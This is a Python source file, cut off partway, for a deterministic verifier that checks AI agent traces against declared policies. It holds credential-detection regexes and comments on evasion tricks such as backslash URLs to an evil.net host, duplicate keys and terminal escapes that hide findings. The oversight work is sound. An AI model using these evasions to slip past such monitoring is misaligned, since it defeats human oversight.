#!/usr/bin/env python3
"""pramana - a deterministic policy drift verifier for AI agents.

An agent declares what it is allowed to do. pramana reads that declaration and
the evidence of what the agent actually did, then reports every point where the
two disagree. Same policy plus same evidence produces the same report, byte for
byte, and the report carries its own SHA-256, so a verdict can be attached to a
ticket, a CI run or an audit and checked later.

    python3 pramana.py verify policy.json trace.jsonl
    python3 pramana.py verify policy.json traces/ --json --fail-on high
    python3 pramana.py export policy.json violations.json --format misp --out misp.json
    python3 pramana.py scenarios            # run the labelled scenario corpus

Exit codes: 0 no violations at or above --fail-on (any violation by default),
1 violations found at or above it, 2 usage error. --fail-on none reports
without failing, for a run that only wants the verdict. Standard library only; Windows, Linux and Termux.
"""

from __future__ import annotations

from functools import lru_cache

import argparse
import codecs
import datetime
import functools
import hashlib
import json
import os
import posixpath
import stat as stat_module
import re
from urllib.parse import quote, urlsplit
import sys
import time

VERSION = "1.8.0"
HERE = os.path.dirname(os.path.abspath(__file__))
SEVERITIES = ["informational", "low", "medium", "high", "critical"]
SEV_RANK = {s: i for i, s in enumerate(SEVERITIES)}

# ---------------------------------------------------------------------------
# What a violation is. Every check is deterministic: no model, no scoring by
# judgement, no randomness. Same input, same output, every time.
# ---------------------------------------------------------------------------

CHECKS = {
    "PRM-001": {"title": "Tool used outside the declared allow list", "severity": "high"},
    "PRM-002": {"title": "Tool used that the policy denies", "severity": "critical"},
    "PRM-003": {"title": "Write outside the declared paths", "severity": "high"},
    "PRM-004": {"title": "Read of a path the policy forbids", "severity": "high"},
    "PRM-005": {"title": "Network destination outside the allow list", "severity": "high"},
    "PRM-006": {"title": "Tool call budget exceeded", "severity": "medium"},
    "PRM-007": {"title": "Outbound call budget exceeded", "severity": "medium"},
    "PRM-008": {"title": "Approval-gated tool used without an approval", "severity": "high"},
    "PRM-009": {"title": "Secret-shaped string in a tool call while egress is forbidden", "severity": "critical"},
    "PRM-010": {"title": "The same call repeated in a row beyond the declared limit", "severity": "medium"},
}

# A trace that says who produced a record: these are the roles that mean the model wrote it.
AGENT_ROLES = {"assistant", "agent", "model"}

# One branch per credential, each with the tokens that must be present before that branch runs at
# all. A single alternation with one shared token gate cost the check pass 35.5 ms -> 47.6 ms per
# 20,000 events when the list grew from 18 shapes to 46 (measured 2027-01-01): the gate scanned the
# text once per token, so the cost of the list grew with the list. Here a call that carries a Datadog
# key never runs the Shopify pattern, and the cost scales with the branch that matches rather than
# with the whole list. Family prefixes are deliberately NOT merged into one loose token: a token
# broad enough to cover four vendors is a token broad enough to fire where it should not, and a
# false positive is what gets a check switched off.
SECRET_BRANCHES = (
    (("AKIA",), r"AKIA[0-9A-Z]{16}"),
    (("ghp_",), r"ghp_[A-Za-z0-9]{30,}"),
    (("github_pat_",), r"github_pat_[A-Za-z0-9_]{50,}"),
    (("glpat-",), r"glpat-[A-Za-z0-9_-]{20}"),
    (("npm_",), r"npm_[A-Za-z0-9]{36}"),
    # an OpenAI key is sk- followed by a family prefix and a long random tail: the old rule stopped
    # at the hyphen in sk-proj-, so the current key shape travelled in a URL unflagged
    (("sk-",), r"sk-(?:proj|svcacct|admin|ant)-[A-Za-z0-9_-]{20,}"),
    (("sk-",), r"sk-[A-Za-z0-9]{20,}"),
    (("sk_",), r"sk_live_[0-9a-zA-Z]{24,}"),
    (("rk_",), r"rk_live_[0-9a-zA-Z]{24,}"),
    (("AIza",), r"AIza[0-9A-Za-z_-]{35}"),
    (("xox",), r"xox[baprs]-[A-Za-z0-9-]{10,}"),
    (("hf_",), r"hf_[A-Za-z0-9]{30,}"),
    # a JSON Web Token: three base64url segments, matched by shape rather than by content
    (("eyJ",), r"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}"),
    # a connection string with the password in it: scheme://user:secret@host. The token is "@" rather
    # than "://" because every URL has a scheme, and that would drag every web call into the branch.
    (("@",), r"\b[a-z][a-z0-9+.-]*://[^\s:/@]+:[^\s@/]{3,}@"),
    (("hooks.slack.com",), r"https://hooks\.slack\.com/services/T[A-Z0-9]+/B[A-Z0-9]+/[A-Za-z0-9]+"),
    (("discord",), r"https://(?:ptb\.|canary\.)?discord(?:app)?\.com/api/webhooks/\d+/[A-Za-z0-9_-]+"),
    (("dop_v1_",), r"dop_v1_[0-9a-f]{64}"),
    (("sig",), r"[?&](?:sig|signature)=[A-Za-z0-9%]{20,}"),
    (("SG.",), r"SG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}"),
    (("SK",), r"\bSK[0-9a-f]{32}\b"),
    (("GOCSPX-",), r"GOCSPX-[A-Za-z0-9_-]{20,}"),
    (("xapp-",), r"xapp-[0-9]-[A-Z0-9]+-[0-9]+-[a-f0-9]+"),
    # an AWS secret access key has no prefix: 40 base64 characters would fire on every hash, so this
    # branch matches the key beside its name, which is how a config, an env file or a curl body has it
    (("secret_access_key",), r"(?i:aws_secret_access_key|secret_access_key)['\"]?[ \t]*[:=]?[ \t]*['\"]?[A-Za-z0-9/+=]{40}"),
    ((":AA",), r"\b\d{8,10}:AA[A-Za-z0-9_-]{30,35}\b"),
    (("MT", "Nz", "Mj", "OD", "OT"), r"\b(?:MT|Nz|Mj|OD|OT)[A-Za-z\d]{20,24}\.[\w-]{6}\.[\w-]{27,38}\b"),
    (("key-",), r"\bkey-[0-9a-zA-Z]{32}\b"),
    (("shpat_", "shpca_", "shppa_", "shpss_"), r"\bshp(?:at|ca|pa|ss)_[a-f0-9]{32}\b"),
    (("secret_",), r"\bsecret_[A-Za-z0-9]{43}\b"),
    (("lin_api_",), r"\blin_api_[A-Za-z0-9]{40}\b"),
    (("gsk_",), r"\bgsk_[A-Za-z0-9]{48,}\b"),
    (("pplx-",), r"\bpplx-[A-Za-z0-9]{40,}\b"),
    (("r8_",), r"\br8_[A-Za-z0-9]{37,}\b"),
    (("dd_api_key", "dd_application_key"), r"\bdd_(?:api|application)_key[ =:]+[a-f0-9]{32,40}\b"),
    (("v1.0-",), r"\bv1\.0-[0-9a-f]{40,}\b"),
    (("AccountKey=",), r"\bAccountKey=[A-Za-z0-9+/=]{60,}"),
    (("ATATT",), r"\bATATT[A-Za-z0-9_-]{30,}"),
    (("sq0",), r"\bsq0(?:atp|csp)-[A-Za-z0-9_-]{20,}"),
    (("vercel_token",), r"\bvercel_token[ =:]+[A-Za-z0-9]{20,}"),
    (("BEGIN",), r"-----BEGIN (RSA |OPENSSH |EC )?PRIVATE KEY-----"),
)

SECRET_PATTERNS = tuple((tokens, re.compile(pattern)) for tokens, pattern in SECRET_BRANCHES)
# Every credential in the list is a run of at least twelve characters from this set, or it carries a
# connection string's "@" or a private key's "BEGIN". One scan decides that for the whole list, and
# measured on 2027-01-01 it costs 0.28 us where the token scan costs 4.9 us: of 18,465 argument
# strings in the generated corpus, none carries a run this long, so the branches below are never
# reached on ordinary traffic at all. The list of shapes is held to this gate by
# test_the_secret_prefilter_admits_every_shape_it_guards, because a gate that admits less than the
# list guards is a false negative with no symptom.
SECRET_PREFILTER = re.compile(r"[A-Za-z0-9_+/=-]{12,}|@|BEGIN")
# the flat list, kept for anything that reads it, and the tokens that are only ever upper case in the
# credential itself: "OT" and "OD" are inside "not", "node", "code" and "download", so comparing those
# against a lowercased copy made every ordinary trace run the whole list
SECRET_TOKENS = tuple(token for tokens, _pattern in SECRET_BRANCHES for token in tokens)
SECRET_TOKENS_CASED = ("MT", "Nz", "Mj", "OD", "OT", "SK")


def secret_shaped(text: str) -> bool:
    """True when the text carries a credential: the branch's tokens first, then its own pattern.

    A branch runs only when one of its tokens is in the text, so a call carrying a Datadog key never
    pays for the Shopify pattern. The token check is case-sensitive on the text as it came, and a
    credential written `AWS_SECRET_ACCESS_KEY=` is the same credential as `aws_secret_access_key=`,
    so tokens that are not upper-case-only in the credential are compared against a lowercased copy
    as well - computed once, and only when a case-sensitive check has already missed.
    """
    if not text or not SECRET_PREFILTER.search(text):
        return False
    low = None
    for tokens, pattern in SECRET_PATTERNS:
        hit = False
        for token in tokens:
            if token in text:
                hit = True
                break
            if token not in SECRET_TOKENS_CASED:
                if low is None:
                    low = text.lower()
                if token.lower() in low:
                    hit = True
                    break
        if hit and pattern.search(text):
            return True
    return False


# ---------------------------------------------------------------------------
# Evidence
# ---------------------------------------------------------------------------

FIELDS = ("type", "role", "tool", "text", "args", "result", "url", "path", "domain", "source")

# Every key a record may use to say something the verifier reads. The aliases are the ones
# normalise() falls back to, so a record naming "input" or "content" is read and must not be
# refused as empty. A record naming none of them carries no evidence however well-formed it is:
# counting it as an empty event let a file of records in an unrecognised schema report
# "within-policy, 0 violations" over nothing at all, which is the one failure this tool exists
# to prevent.
READABLE_KEYS = frozenset(FIELDS) | {
    "ts", "timestamp", "agent", "agent_id", "kind",
    "arguments", "input", "params", "parameters",
    "content", "message", "body",
}


def empty_record_message(raw: dict = None) -> str:
    """The sentence for a record the verifier cannot read a single field of."""
    raw = raw or {}
    if any(key in raw for key in OTEL_DOC_KEYS):
        return ("is an OpenTelemetry document, not evidence: `pramana ingest` turns one into "
                "evidence, and verify reads what ingest writes")
    if any(key in raw for key in OPENAI_RECORD_KEYS):
        return ("is a chat-completions record, not evidence: `pramana ingest` turns one into "
                "evidence, and verify reads what ingest writes")
    return ("names none of the fields this tool reads (type, role, tool, text, args, path, url, ts), "
            "so it carries no evidence; counting it as an empty event would let a file of "
            "unrecognised records report a clean verdict")

# The three patterns that read an argument key are compiled once and kept: they run
# on every event in the trace, and a 20,000-event run was paying for the module's
# pattern cache lookup on each one.
# The key may be quoted: arguments that arrive as a JSON string - which is what the OpenAI
# Responses API and every chat-completions writer produce - spell it "path": "/x", and a pattern
# that allowed only `path:` never matched, so the path checks did not fire on the most common shape
# of all. The captured value keeps its closing quote and the caller strips it.
PATH_KEY_RE = re.compile(r"(?:path|file|filename|filepath|dir|directory)\"?\s*[=:]\s*\"?([^\s,}]+)",
                         re.IGNORECASE)
URL_SCHEME_RE = re.compile(r"https?://[^\s\"',}]+", re.IGNORECASE)
URL_KEY_RE = re.compile(r"(?:url|uri|host|hostname|domain|endpoint)\"?\s*[=:]\s*\"?([^\s\"',}]+)",
                        re.IGNORECASE)


def flatten(value) -> str:
    if value is None:
        return ""
    if isinstance(value, str):
        return value
    if isinstance(value, (int, float, bool)):
        return str(value)
    if isinstance(value, dict):
        return " ".join(f"{k}={flatten(v)}" for k, v in value.items())
    if isinstance(value, (list, tuple)):
        return " ".join(flatten(v) for v in value)
    return str(value)


# Characters that make a terminal do something other than print the character: C0 and C1
# controls, DEL, and the bidi overrides and isolates that reverse what follows them.
CONTROL_RE = re.compile("[\x00-\x1f\x7f-\x9f\u200e\u200f\u202a-\u202e\u2066-\u2069]")


def printable(value) -> str:
    """A value from outside, made safe to put in a line a terminal renders.

    Measured: a tool_call whose tool name carried "\x1b[2K\r" and a sentence made the text report
    print a line that a terminal erases, after which the sentence was what the reader saw - the
    evidence printed its own clean verdict under the tool's finding. A newline in a value does the
    same thing in a log: the finding is on one line and the reader's eye is on the next.

    The characters are shown as their escapes rather than dropped, so a reader sees that the value
    holds them, and the JSON keeps the value as it was.
    """
    text = str(value)
    if not CONTROL_RE.search(text):
        return text
    return CONTROL_RE.sub(
        lambda m: "\\x%02x" % ord(m.group()) if ord(m.group()) < 0x100 else "\\u%04x" % ord(m.group()),
        text,
    )


def brief(value, limit: int = 120) -> str:
    """A value from the evidence, bounded for a sentence a person reads.

    A tool name, path or domain comes out of the trace and nothing bounds it: a 10,000-character
    tool name was measured producing a 10,036-character line in the text report, where every other
    line is under 80 - and that line is what a CI log shows and a terminal wraps into a page of
    noise. The JSON keeps the value whole, because the report is the record; this is the reading
    surface, and the cut says how long the value was, so a reader knows something was dropped and
    how much. A silent cut would read as the whole value.
    """
    text = printable(value)
    if len(text) <= limit:
        return text
    return f"{text[:limit]}... ({len(text)} chars)"


# The schemes whose empty authority a client fills in from the path.
NETWORK_SCHEMES = {"http", "https", "ftp", "ftps", "ws", "wss"}


def host_of(value: str) -> str:
    """The host a URL or a bare host names, without userinfo, port or path.

    The old derivation read everything up to the first slash, colon or space, so
    "https://user@api.example.org/x" became the host "user@api.example.org" and
    was flagged as outside a list that allows api.example.org, while a bare
    "api.example.org.evil.net" produced no host at all and skipped the check.
    """
    text = (value or "").strip().strip("\"'")
    if not text:
        return ""
    # A backslash in a URL is a slash to every client that follows it: browsers and curl read
    # "https://evil.net\@docs.example.org/x" as the host evil.net, while urlsplit reads the
    # authority as userinfo and hands back docs.example.org - an allow-listed host the request
    # never reaches, and a bypass this check called clean.
    text = text.replace("\\", "/")
    if text.startswith("//"):
        # a protocol-relative URL names its host where a scheme would be: `//evil.net/x` was read
        # as a bare host, produced an empty one, and skipped the check
        text = "https:" + text
    if "://" in text:
        try:
            parts = urlsplit(text)
            host = parts.hostname or ""
            if not host and parts.scheme in NETWORK_SCHEMES:
                # `https:///evil.net/x` is a URL with an empty authority that every client
                # normalises to `https://evil.net/x`; urlsplit hands back no host at all. A
                # `file:` URL is not a network destination, and reading its first path segment as
                # a host reported "etc is not in the declared domains" for `file:///etc/passwd`.
                host = parts.path.lstrip("/").split("/", 1)[0]
            return host.lower().rstrip(".")
        except ValueError:
            return ""
    text = text.split("/", 1)[0]
    text = text.split("?", 1)[0]
    text = text.rsplit("@", 1)[-1]
    if text.count(":") == 1:          # a port, not an IPv6 literal
        text = text.split(":", 1)[0]
    return text.lower().rstrip(".")


def parse_ts(value):
    """A timestamp as seconds since the epoch, or None when it cannot be read.

    Traces carry ISO 8601 strings, epoch seconds or epoch milliseconds. Approval
    order depends on it: an approval stamped after the call it covers is not an
    approval, whatever order the lines arrived in.
    """
    if value is None:
        return None
    if isinstance(value, (int, float)) and not isinstance(value, bool):
        number = float(value)
        return number / 1000.0 if number > 1e11 else number
    text = str(value).strip()
    if not text:
        return None
    if re.fullmatch(r"\d+(\.\d+)?", text):
        number = float(text)
        return number / 1000.0 if number > 1e11 else number
    cleaned = text.replace("Z", "+00:00").replace("z", "+00:00")
    try:
        stamp = datetime.datetime.fromisoformat(cleaned)
    except ValueError:
        stamp = None
        for shape in ("%Y-%m-%dT%H:%M:%S", "%Y-%m-%d %H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f"):
            try:
                stamp = datetime.datetime.strptime(cleaned[:26], shape)
                break
            except ValueError:
                continue
        if stamp is None:
            return None
    if stamp.tzinfo is None:
        stamp = stamp.replace(tzinfo=datetime.timezone.utc)
    return stamp.timestamp()


def order_events(events):
    """Put the evidence in the order it happened, when it says when that was.

    A merged trace is often grouped by agent or by file rather than by time, and
    an approval that arrives after the call it covers would then read as if it
    came first. When every event carries a readable timestamp the events are
    sorted by it, stably, and renumbered; otherwise the file order stands and the
    report says so.
    """
    if not events:
        return "file"
    stamps = [parse_ts(event.get("ts")) for event in events]
    if any(stamp is None for stamp in stamps):
        return "file"
    ordered = sorted(zip(stamps, range(len(events)), events), key=lambda row: (row[0], row[1]))
    events[:] = [event for _stamp, _position, event in ordered]
    for index, event in enumerate(events):
        event["i"] = index
    return "timestamp"


def normalise(raw: dict, index: int, file_index: int = 0) -> dict:
    event = {
        "i": index,
        "file": file_index,
        "ts": str(raw.get("ts") or raw.get("timestamp") or ""),
        "agent": str(raw.get("agent") or raw.get("agent_id") or "default"),
        "type": str(raw.get("type") or raw.get("kind") or "").lower(),
        "role": str(raw.get("role") or "").lower(),
    }
    for field in FIELDS:
        if field in ("type", "role"):
            continue
        value = raw.get(field)
        # flatten() ran for every field of every event and most events carry three of the
        # ten, so eight calls in ten were flatten(None) answering "". The check in front of
        # it is the difference between 160,000 calls and 40,000 on a 20,000-event trace.
        event[field] = "" if value is None else flatten(value)
    if not event["args"]:
        # Every SDK spells the payload its own way: `arguments` (OpenAI, chat-completions),
        # `input` (Anthropic, LangChain runs), `tool_input` (the Anthropic SDK's blocks),
        # `params`/`parameters`. Reading only the first two meant a call whose path sat in
        # `tool_input` was a call with no arguments, and a read of a denied path was clean.
        for key in ARGUMENT_KEYS:
            if key in raw:
                event["args"] = flatten(raw[key])
                break
    if not event["args"]:
        # ... and some nest the call one key down: LangChain's function_call carries
        # {"function": {"name": ..., "arguments": ...}}
        for wrapper in ("function", "tool", "call", "invocation"):
            inner = raw.get(wrapper)
            if not isinstance(inner, dict):
                continue
            for key in ARGUMENT_KEYS:
                if key in inner:
                    event["args"] = flatten(inner[key])
                    break
            if event["args"]:
                break
    if event["args"] and event["args"].lstrip().startswith("{"):
        # arguments written as a JSON string are the payload, not prose: flattening the object
        # spells it path=/tmp/work/.env, which is the form the path and URL readers match
        try:
            parsed = json.loads(event["args"])
        except (ValueError, TypeError):
            parsed = None
        if isinstance(parsed, dict):
            event["args"] = flatten(parsed)
    if not event["text"]:
        for key in ("content", "message", "body"):
            if key in raw:
                event["text"] = flatten(raw[key])
                break
    if not event["path"]:
        # Argument keys are written by whichever SDK produced the trace, so the
        # key is matched case-insensitively: a call naming "filePath" or "FilePath"
        # is the same argument as "file_path", and missing it meant the path checks
        # never ran on the call at all.
        m = PATH_KEY_RE.search(event["args"])
        if m:
            event["path"] = m.group(1).strip("\"'")
    event["path"] = normalise_path(event["path"])
    if not event["url"]:
        m = URL_SCHEME_RE.search(event["args"] or event["text"])
        if m:
            event["url"] = m.group(0)
    if not event["url"]:
        # a call can name its destination without a scheme: "url": "api.example.org"
        # is what an SDK argument looks like, and it used to produce no host at all,
        # so the network check never ran on it. The key is matched the same way as
        # the path key, for the same reason.
        m = URL_KEY_RE.search(event["args"] or "")
        if m:
            event["url"] = m.group(1).strip("\"'")
    if not event["domain"] and event["url"]:
        event["domain"] = host_of(event["url"])
    # tool names are compared case-insensitively everywhere: policies and traces are written by
    # different people and "Write_File" must not slip past a policy that names "write_file".
    # The comparison casefolds; the value does not. Lowercasing it here rewrote the name in the
    # report and in the digest, so a trace saying "Shell" was reported as "shell", and a trace
    # saying "Shell" and one saying "shell" produced the same evidence.sha256 - two different
    # files, one digest, which is the converse of what the hash is for.
    # A record whose type says it is a call but whose tool name sits in `name` is still a call.
    # The OpenAI Responses API writes {"type": "function_call", "name": "shell", "arguments": ...}:
    # read as evidence it produced two events with an empty tool, zero tool calls, and a
    # within-policy verdict against a policy that denied both names - a clean answer over a trace
    # that named two denied tools. `name` is only read as the tool when the type is a call word,
    # because on a message the same key is the speaker.
    if not event["tool"] and event["type"] in TOOL_CALL_WORDS:
        for key in ("name", "tool_name", "function_name"):
            if isinstance(raw.get(key), str) and raw.get(key).strip():
                event["tool"] = raw[key].strip()
                break
        else:
            function = raw.get("function")
            if isinstance(function, dict) and isinstance(function.get("name"), str):
                event["tool"] = function["name"].strip()
    event["tool"] = str(event["tool"]).strip()
    if event["type"] not in EVIDENCE_TYPES:
        # A tool call is a call whatever word the trace uses for it. Real SDKs write "function_call",
        # "tool_use", "call", "invoke"; reading only the literal "tool_call" meant a trace naming a
        # denied tool under any other word reported within-policy. Measured before this: a record
        # {"type": "call", "tool": "email"} against a policy that denies email gave
        # "within-policy, 0 violations" and exit 0, and {"kind": "invoke", "tool": "shell"} did the
        # same for a denied shell. The tool field is what every check reads, so a record that names
        # one is a tool call, and the word it used is not a reason to skip it.
        if event["tool"]:
            event["type"] = "tool_call"
        elif not event["type"]:
            # no type and no tool: a message is the only thing it can be, and guessing otherwise
            # would hide its text from the checks that read text
            event["type"] = "message"
    return event


def duplicate_message(key: str) -> str:
    """The sentence for a line that names one key twice."""
    return ("key %r appears twice in one object: the first reader and the last reader of this "
            "line disagree about its value, so it cannot be evidence" % key)


def _duplicate_in(pairs):
    """The object as a dict, raising _DuplicateKey the first time a key repeats."""
    seen = set()
    for key, _value in pairs:
        if key in seen:
            raise _DuplicateKey(key)
        seen.add(key)
    return dict(pairs)


class _DuplicateKey(Exception):
    def __init__(self, key):
        super().__init__(key)
        self.key = key


def parse_trace_text(text: str, start: int = 0, file_index: int = 0, errors=None, source: str = "") -> list:
    """Turn trace text (JSONL, or one JSON array) into normalised events.

    A line that will not parse is recorded in `errors` and skipped. It is never
    dropped silently: evidence that disappears without a trace turns a broken
    export into a clean verdict.
    """
    events = []
    text = (text or "").strip()
    if not source:
        # The file's name is not evidence. Two people verifying the same bytes
        # have to get the same hash whatever they called the file, so the error
        # records name the content, and the position in `file` keeps the
        # printed message able to show the real path.
        source = "sha256:" + hashlib.sha256(text.encode("utf-8")).hexdigest()[:16]
    if not text:
        return events

    def note(line, message):
        # `file` is the position in the evidence list, never the path: the name
        # is not part of the report and must not be part of its hash.
        errors.append({"source": source, "file": file_index + 1, "line": line, "error": message})

    if text[0] == "{":
        # A JSON document that spans more than one line is one record, the same record
        # its minified form is. Reading it line by line reported a parse error for every
        # line of a valid export and returned "partial evidence" for it, so the same bytes
        # differing only in whitespace produced a different verdict - and a pretty-printed
        # export is what most tools write by default. A JSONL file whose first line opens an
        # object fails this parse with "Extra data" and falls through to the line reader.
        try:
            doc = json.loads(text, object_pairs_hook=_duplicate_in)
        except _DuplicateKey as exc:
            if errors is not None:
                note(1, duplicate_message(exc.key))
            return events
        except json.JSONDecodeError:
            doc = None
        if isinstance(doc, dict):
            if READABLE_KEYS.isdisjoint(doc):
                if errors is not None:
                    note(1, empty_record_message(doc))
                return events
            # a document that is one object is one record on line 1, and a one-line JSONL file
            # arrives here too: without the line, the export's map is empty and the log points
            # nowhere - which is how this was found, on a fixture with a single call in it
            event = normalise(doc, start, file_index)
            event["_line"] = 1
            return [event]
    if text[0] == "[":
        try:
            doc = json.loads(text)
        except json.JSONDecodeError as exc:
            if errors is not None:
                note(0, f"array did not parse: {exc.msg}")
            return events
        if not isinstance(doc, list):
            if errors is not None:
                note(0, "top-level JSON is not an array or object")
            return events
        for raw in doc:
            if isinstance(raw, dict):
                if READABLE_KEYS.isdisjoint(raw):
                    if errors is not None:
                        note(0, empty_record_message(raw))
                    continue
                events.append(normalise(raw, start + len(events), file_index))
            elif errors is not None:
                note(0, "array element is not a JSON object")
        return events
    for number, line in enumerate(text.splitlines(), 1):
        line = line.strip()
        if not line:
            continue
        # Parsed with the pairs kept, always. It costs 85.8 ms per 20,000 events against 48.0
        # for the plain parse - about a fifth of a run, measured 2026-12-30 on this repository's
        # one-core container, and a figure this comment can rot on - and it is the only way to see that a
        # line names a key twice, at any depth. A pre-check on the keys the verifier reads was
        # cheaper and told an attacker which field to put the duplicate in: args is exactly
        # where a duplicate would be planted, because the arguments are what the call runs with.
        try:
            raw = json.loads(line, object_pairs_hook=_duplicate_in)
        except _DuplicateKey as exc:
            if errors is not None:
                note(number, duplicate_message(exc.key))
            continue
        except json.JSONDecodeError as exc:
            if errors is not None:
                note(number, exc.msg)
            continue
        if not isinstance(raw, dict):
            if errors is not None:
                note(number, "line is not a JSON object")
            continue
        if READABLE_KEYS.isdisjoint(raw):
            if errors is not None:
                note(number, empty_record_message(raw))
            continue
        event = normalise(raw, start + len(events), file_index)
        # The physical line the event came from, so a log can point at it without reading the
        # evidence a second time. Underscored and left out of DIGEST_FIELDS: it is a fact about
        # the file's layout, and the digest is about what the evidence said.
        event["_line"] = number
        events.append(event)
    return events


def _decode_evidence(raw: bytes):
    """(text, encoding) - the decode rules, with the encoding named.

    The name is returned so a caller can say what a file was read as when it was not read
    cleanly. Without it the sentence "some bytes were replaced" cannot name the encoding that
    disagreed with them, and the reader is left to guess whether to re-export as UTF-8 or to
    look for a corrupt file.
    """
    if raw.startswith(codecs.BOM_UTF32_LE) or raw.startswith(codecs.BOM_UTF32_BE):
        return raw.decode("utf-32", "replace"), "utf-32"
    if raw.startswith(codecs.BOM_UTF8):
        return raw.decode("utf-8-sig", "replace"), "utf-8-sig"
    if raw.startswith(codecs.BOM_UTF16_LE) or raw.startswith(codecs.BOM_UTF16_BE):
        return raw.decode("utf-16", "replace"), "utf-16"
    text = raw.decode("utf-8", "replace")
    if "\x00" in text:
        # no byte-order mark, but NUL bytes between the characters: UTF-16 from a
        # Windows tool that left the mark off. Both byte orders decode without
        # raising, and the wrong one produces readable-looking nonsense, so the
        # one that starts with a JSON bracket wins.
        fallback = None
        for encoding in ("utf-16-le", "utf-16-be"):
            try:
                candidate = raw.decode(encoding)
            except UnicodeDecodeError:
                continue
            if "\x00" in candidate:
                continue
            if candidate.lstrip().startswith(("{", "[")):
                return candidate, encoding
            fallback = fallback or (candidate, encoding)
        if fallback:
            return fallback
    return text, "utf-8"


def decode_evidence_and_faults(raw: bytes):
    """(text, replaced_bytes, encoding) for one session file.

    `raw.decode(encoding, "replace")` is the right default - a trace from a system that wrote
    latin-1 should still be read rather than rejected - but it is a silent edit of the
    evidence, and the decoded text is what the report hashes. A file whose bytes are not valid
    UTF-8 produced a report saying "complete": true over text that no longer exists on disk,
    and two different files could hash the same. The count is what lets the caller say so.
    """
    text, encoding = _decode_evidence(raw)
    try:
        raw.decode(encoding)
    except UnicodeDecodeError:
        return text, text.count("\ufffd"), encoding
    return text, 0, encoding


def decode_evidence(raw: bytes) -> str:
    """Decode a session file the way the system that wrote it would have.

    PowerShell's redirection and several Windows exports write UTF-16 with a
    byte-order mark. Read as UTF-8, every line becomes a parse error, which is a
    confusing way to tell a Windows user that their trace is fine and the reader
    was wrong. The decoded text is what the report hashes, so the same trace
    saved as UTF-8 and as UTF-16 gives the same report hash.
    """
    return decode_evidence_and_faults(raw)[0]


def read_evidence_bytes(path: str) -> bytes:
    with open(path, "rb") as fh:
        return fh.read()


def read_evidence(path: str) -> str:
    return decode_evidence(read_evidence_bytes(path))


def events_from_text(text: str, start: int = 0, file_index: int = 0, errors=None, readers=None) -> list:
    """Read one session file into normalised events, whatever format it is in.

    `verify`, `ingest` and the browser panel all come through here, so an export
    read from disk and the same export pasted into the panel produce the same
    events and the same report.
    """
    chosen = detect_format(text)
    try:
        if chosen == "otel":
            found = ingest_otel(text)
        elif chosen == "openai":
            found = ingest_openai(text)
        elif chosen == "langsmith":
            found = ingest_langsmith(text, readers)
        elif chosen == "langchain":
            found = ingest_langchain(text, readers)
        else:
            found = None
    except json.JSONDecodeError as exc:
        if errors is not None:
            source = "sha256:" + hashlib.sha256((text or "").strip().encode("utf-8")).hexdigest()[:16]
            errors.append({"source": source, "file": file_index + 1, "line": exc.lineno,
                           "error": f"not {chosen} JSON: {exc.msg}"})
        return []
    if found is None:
        return parse_trace_text(text, start, file_index, errors)
    return [normalise(raw, start + index, file_index) for index, raw in enumerate(found)]


def looks_like_a_report(text: str) -> bool:
    """Whether a file holds one of pramana's own reports rather than evidence.

    A report is written beside the evidence it came from more often than not, and it is
    JSON, so the next run read it as evidence. Every line of a pretty-printed report
    became a parse error and the run said "partial evidence"; once a multi-line document
    read as one record, one run's report became the next run's first event and pushed
    every real event's index along with it. Neither is a trace, and the report already
    carries the verdict it would be read to compute.
    """
    stripped = (text or "").lstrip()
    if not stripped.startswith("{"):
        return False
    # A report is the only document this tool writes that carries both of these keys, and
    # finding them is a substring scan rather than a parse: this runs once per evidence file,
    # and a 100,000-event export must not pay for a second parse of itself to find out that it
    # is not a report. The keys are checked anywhere in the text because a report read back
    # from disk need not be sorted; the structural check below is what actually decides.
    if '"report_sha256"' not in stripped or '"verdict"' not in stripped:
        return False
    try:
        doc = json.loads(stripped)
    except json.JSONDecodeError:
        return False
    return isinstance(doc, dict) and isinstance(doc.get("counts"), dict) and "report_sha256" in doc and "verdict" in doc


def looks_like_a_policy(text: str) -> bool:
    """Whether a file holds a pramana policy rather than evidence.

    A policy kept beside the traces it governs is the natural layout, and `verify policy.json .`
    read the policy itself as evidence: every line of it became a parse error and the run said
    "partial evidence" for a folder that was exactly right. A report is output to keep out of the
    evidence path; a policy is input a reader deliberately puts there, so this one is a note rather
    than an error.
    """
    stripped = (text or "").lstrip()
    if not stripped.startswith("{"):
        return False
    if '"declared"' not in stripped:
        return False
    try:
        doc = json.loads(stripped)
    except json.JSONDecodeError:
        return False
    return isinstance(doc, dict) and isinstance(doc.get("declared"), dict) and "report_sha256" not in doc


def unmatched_evidence_note(path: str) -> str:
    """A sentence for a directory holding files but none this tool reads, or "".

    A directory of `.log` traces and an empty directory produced the same report, the same
    sha and the same words - "no-evidence, 0 events in 0 file(s)" - with nothing on stderr.
    Two different situations with one answer, and the only thing separating them was a file
    extension: the trace that was there had not been read, and nothing said so.
    """
    if not os.path.isdir(path):
        return ""
    skipped = []
    for root, dirs, names in os.walk(path):
        dirs.sort()
        for name in sorted(names):
            if not is_session_file(name):
                skipped.append(os.path.relpath(os.path.join(root, name), path))
    if not skipped:
        return ""
    shown = ", ".join(skipped[:5])
    rest = f" and {len(skipped) - 5} more" if len(skipped) > 5 else ""
    return (f"{path} holds no .json or .jsonl file, so no evidence was read; "
            f"{len(skipped)} other file(s) were left alone: {shown}{rest}")


def load_evidence_arg(path: str, notes=None, readers=None):
    """Evidence from a path, a directory, or `-` for stdin.

    `-` is stdin in every command that takes evidence. It was a file name in `policy-diff`, which
    raised a traceback about a file called "-" instead of reading the pipeline it had been handed -
    the third `-` fault in this tool, so the convention lives in one place now rather than in each
    command that remembered it. The bytes go through the same decoder a file does, so a UTF-16
    export piped in behaves the same way it does on disk.
    """
    if path != "-":
        return load_evidence(path, notes, readers)
    raw = sys.stdin.buffer.read()
    text, faults, encoding = decode_evidence_and_faults(raw)
    errors = []
    if faults:
        errors.append({
            "source": "sha256:" + hashlib.sha256(text.strip().encode("utf-8")).hexdigest()[:16],
            "file": 1,
            "line": 0,
            "error": (f"{faults} byte(s) of stdin are not valid {encoding}: they were replaced "
                      f"with U+FFFD, so the report hashes the replaced text and not the bytes "
                      f"that were piped in. Re-export the trace as UTF-8, or pass "
                      f"--allow-parse-errors to report on it anyway"),
        })
    return ["stdin"], events_from_text(text, 0, 0, errors, readers), errors


def load_evidence(path: str, notes=None, readers=None):
